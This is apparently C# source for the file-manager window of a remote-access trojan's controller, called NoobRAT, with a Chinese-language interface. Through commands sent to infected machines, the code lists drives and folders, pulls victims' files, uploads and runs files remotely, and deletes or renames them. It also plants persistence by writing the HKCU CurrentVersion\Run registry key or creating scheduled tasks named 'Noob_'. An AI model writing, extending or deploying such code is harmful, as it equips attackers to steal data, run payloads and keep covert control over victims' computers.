using System;
using System.Collections.Generic;
using System.Collections.ObjectModel;
using System.IO;
using System.Linq;
using System.Text;
using System.Windows;
using Microsoft.Win32;
using NoobRAT.Net;

namespace NoobRAT
{
    public partial class FileManagerWindow : Window
    {
        private readonly ServerCore _server;
        private readonly OnlineClient _client;
        private readonly ObservableCollection<FsEntry> _entries = new ObservableCollection<FsEntry>();
        private readonly Dictionary<string, FileStream> _streams = new Dictionary<string, FileStream>();
        private readonly string _downloadDir;
        private string _current = "C:\\";
        private bool _syncDrive;

        public FileManagerWindow(ServerCore server, OnlineClient client)
        {
            InitializeComponent();
            _server = server;
            _client = client;
            Title = $"文件管理 - {client.Host} ({client.Ip})";

            _downloadDir = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "Downloads", SafeName(client.Host));
            FileList.ItemsSource = _entries;

            _server.FileFrame += OnFrame;
            _server.Send(_client.Id, "DRIVES");
        }

        private FsEntry Selected => FileList.SelectedItem as FsEntry;

        private void RequestList(string path)
        {
            _server.Send(_client.Id, "LIST|" + path);
            SetStatus("正在读取目录：" + path);
        }

        private void OnFrame(long id, string header, byte[] payload)
        {
            if (id != _client.Id) return;
            Dispatcher.Invoke(() =>
            {
                try
                {
                    if (header.StartsWith("DRIVES|"))
                    {
                        var drives = header.Substring("DRIVES|".Length).Split('|')
                            .Where(x => !string.IsNullOrWhiteSpace(x)).ToList();
                        _syncDrive = true;
                        DriveBox.Items.Clear();
                        foreach (var d in drives) DriveBox.Items.Add(d);
                        if (DriveBox.Items.Count > 0)
                        {
                            DriveBox.SelectedIndex = 0;
                            _syncDrive = false;
                            RequestList(drives[0]);
                        }
                        else _syncDrive = false;
                    }
                    else if (header.StartsWith("LIST|"))
                    {
                        _current = header.Substring("LIST|".Length);
                        PathText.Text = _current;
                        string root = Path.GetPathRoot(_current);
                        _syncDrive = true;
                        DriveBox.SelectedItem = root;
                        _syncDrive = false;
                        ParseList(payload);
                        SetStatus($"共 {_entries.Count} 项");
                    }
                    else if (header.StartsWith("LISTERR|"))
                    {
                        SetStatus("列出目录失败：" + header.Substring("LISTERR|".Length));
                    }
                    else if (header == "UPLOADOK")
                    {
                        SetStatus("上传完成");
                    }
                    else if (header.StartsWith("FILE|DONE|"))
                    {
                        var p = header.Split('|');
                        FinishDownload(p.Length > 2 ? p[2] : "");
                    }
                    else if (header.StartsWith("FILE|"))
                    {
                        var p = header.Split('|');
                        AppendChunk(p.Length > 1 ? p[1] : "", payload);
                    }
                    else if (header.StartsWith("ERR|"))
                    {
                        SetStatus("错误：" + header.Substring(4));
                    }
                }
                catch (Exception ex)
                {
                    SetStatus("处理文件数据出错：" + ex.Message);
                }
            });
        }

        private void ParseList(byte[] payload)
        {
            _entries.Clear();
            string text = Encoding.UTF8.GetString(payload);
            foreach (var line in text.Split('\n'))
            {
                if (string.IsNullOrWhiteSpace(line)) continue;
                var p = line.Split('|');
                if (p.Length < 4) continue;
                bool isDir = p[0] == "DIR";
                long size = long.TryParse(p[2], out long s) ? s : 0;
                long ticks = long.TryParse(p[3], out long t) ? t : 0;
                _entries.Add(new FsEntry
                {
                    Name = p[1],
                    IsDir = isDir,
                    Size = size,
                    Modified = new DateTime(ticks)
                });
            }
        }

        private void AppendChunk(string name, byte[] data)
        {
            if (_streams.TryGetValue(name, out var fs))
                fs.Write(data, 0, data.Length);
        }

        private void FinishDownload(string name)
        {
            if (_streams.TryGetValue(name, out var fs))
            {
                fs.Close();
                _streams.Remove(name);
            }
            string local = Path.Combine(_downloadDir, name);
            SetStatus("已下载到：" + local);
        }

        private string RemotePath(FsEntry e) => Path.Combine(_current, e.Name);

        private void DriveBox_SelectionChanged(object sender, System.Windows.Controls.SelectionChangedEventArgs e)
        {
            if (_syncDrive) return;
            if (DriveBox.SelectedItem is string drive) RequestList(drive);
        }

        private void Back_Click(object sender, RoutedEventArgs e)
        {
            string parent = Path.GetDirectoryName(_current.TrimEnd('\\'));
            if (!string.IsNullOrEmpty(parent)) RequestList(parent);
        }

        private void FileList_DoubleClick(object sender, RoutedEventArgs e)
        {
            var entry = Selected;
            if (entry != null && entry.IsDir) RequestList(RemotePath(entry));
        }

        private void Download_Click(object sender, RoutedEventArgs e)
        {
            var entry = Selected;
            if (entry == null || entry.IsDir) { SetStatus("请先选择一个文件"); return; }

            Directory.CreateDirectory(_downloadDir);
            string local = Path.Combine(_downloadDir, entry.Name);
            try
            {
                _streams[entry.Name] = new FileStream(local, FileMode.Create, FileAccess.Write);
            }
            catch (Exception ex)
            {
                SetStatus("打开本地文件失败：" + ex.Message);
                return;
            }
            _server.Send(_client.Id, "DOWNLOAD|" + RemotePath(entry));
            SetStatus("正在下载：" + entry.Name);
        }

        private void Upload_Click(object sender, RoutedEventArgs e)
        {
            var dlg = new OpenFileDialog { Filter = "所有文件 (*.*)|*.*" };
            if (dlg.ShowDialog() != true) return;

            string local = dlg.FileName;
            string name = Path.GetFileName(local);
            string remote = Path.Combine(_current, name);
            _server.Send(_client.Id, "UPLOAD|" + remote);

            try
            {
                using (var fs = File.OpenRead(local))
                {
                    var buf = new byte[65536];
                    int idx = 0;
                    int read;
                    while ((read = fs.Read(buf, 0, buf.Length)) > 0)
                    {
                        var chunk = new byte[read];
                        Array.Copy(buf, chunk, read);
                        _server.Send(_client.Id, $"FILE|{name}|{idx}|{(read < buf.Length ? 1 : 0)}", chunk);
                        idx++;
                    }
                }
                _server.Send(_client.Id, "FILE|DONE|" + name + "|" + new FileInfo(local).Length, null);
                SetStatus("正在上传：" + name);
            }
            catch (Exception ex)
            {
                SetStatus("上传失败：" + ex.Message);
            }
        }

        private void Run_Click(object sender, RoutedEventArgs e)
        {
            var entry = Selected;
            if (entry == null) { SetStatus("请先选择一个文件"); return; }
            _server.Send(_client.Id, "RUN|" + RemotePath(entry));
            SetStatus("已发送运行指令：" + entry.Name);
        }

        private bool IsExeSelected => Selected != null && !Selected.IsDir &&
            string.Equals(Path.GetExtension(Selected.Name), ".exe", StringComparison.OrdinalIgnoreCase);

        private void OpenMenu(System.Windows.Controls.Button btn, System.Windows.Controls.ContextMenu menu)
        {
            menu.PlacementTarget = btn;
            menu.Placement = System.Windows.Controls.Primitives.PlacementMode.Bottom;
            menu.IsOpen = true;
        }

        private void AutoDirBtn_Click(object sender, RoutedEventArgs e) => OpenMenu(AutoDirBtn, AutoDirMenu);
        private void AutoDirectBtn_Click(object sender, RoutedEventArgs e) => OpenMenu(AutoDirectBtn, AutoDirectMenu);

        private string AutoTaskName()
        {
            string n = Path.GetFileNameWithoutExtension(Selected.Name);
            return "Noob_" + n;
        }

        private void AutoRegDirect_Click(object sender, RoutedEventArgs e) => AutoStart(true, false);
        private void AutoRegWorkDir_Click(object sender, RoutedEventArgs e) => AutoStart(true, true);
        private void AutoTaskDirect_Click(object sender, RoutedEventArgs e) => AutoStart(false, false);
        private void AutoTaskWorkDir_Click(object sender, RoutedEventArgs e) => AutoStart(false, true);

        private void AutoStart(bool reg, bool workDir)
        {
            var entry = Selected;
            if (!IsExeSelected) { SetStatus("请先选择一个 exe 文件"); return; }
            string exe = RemotePath(entry);
            string dir = workDir ? Path.GetDirectoryName(exe) : "";
            string method = reg ? "注册表 RUN" : "计划任务";
            string mode = workDir ? "同目录" : "直接";
            var result = MessageBox.Show($"确认设置{mode}自启动（{method}）？\n{exe}",
                "开机自启", MessageBoxButton.OKCancel, MessageBoxImage.Information);
            if (result != MessageBoxResult.OK) return;

            string name = AutoTaskName();
            if (reg)
                _server.Send(_client.Id, "AUTOREG|HKCU|Software\\Microsoft\\Windows\\CurrentVersion\\Run|" + name + "|" + exe + "|" + dir);
            else
                _server.Send(_client.Id, "AUTOTASK|" + name + "|" + exe + "|" + dir);
            SetStatus($"已发送{mode}自启动（{method}）指令：" + entry.Name);
        }

        private void Delete_Click(object sender, RoutedEventArgs e)
        {
            var entry = Selected;
            if (entry == null) { SetStatus("请先选择要删除的项"); return; }

            var result = MessageBox.Show($"确认删除「{entry.Name}」？", "确认删除",
                MessageBoxButton.OKCancel, MessageBoxImage.Warning);
            if (result != MessageBoxResult.OK) return;

            _server.Send(_client.Id, "DEL|" + RemotePath(entry));
            SetStatus("已发送删除指令：" + entry.Name);
            RequestList(_current);
        }

        private void Rename_Click(object sender, RoutedEventArgs e)
        {
            var entry = Selected;
            if (entry == null) { SetStatus("请先选择要重命名的项"); return; }

            string newName = InputDialog.Show(this, "重命名", "新名称：", entry.Name);
            if (string.IsNullOrWhiteSpace(newName) || newName == entry.Name) return;

            string oldPath = RemotePath(entry);
            string newPath = Path.Combine(_current, newName.Trim());
            _server.Send(_client.Id, "RENAME|" + oldPath + "|" + newPath);
            SetStatus("已发送重命名指令：" + entry.Name + " -> " + newName.Trim());
            RequestList(_current);
        }

        private void SetStatus(string s) => StatusText.Text = s;

        private static string SafeName(string s)
        {
            foreach (var c in Path.GetInvalidFileNameChars()) s = s.Replace(c, '_');
            return string.IsNullOrEmpty(s) ? "client" : s;
        }

        protected override void OnClosed(EventArgs e)
        {
            _server.FileFrame -= OnFrame;
            foreach (var fs in _streams.Values) { try { fs.Close(); } catch { } }
            _streams.Clear();
            base.OnClosed(e);
        }
    }
}
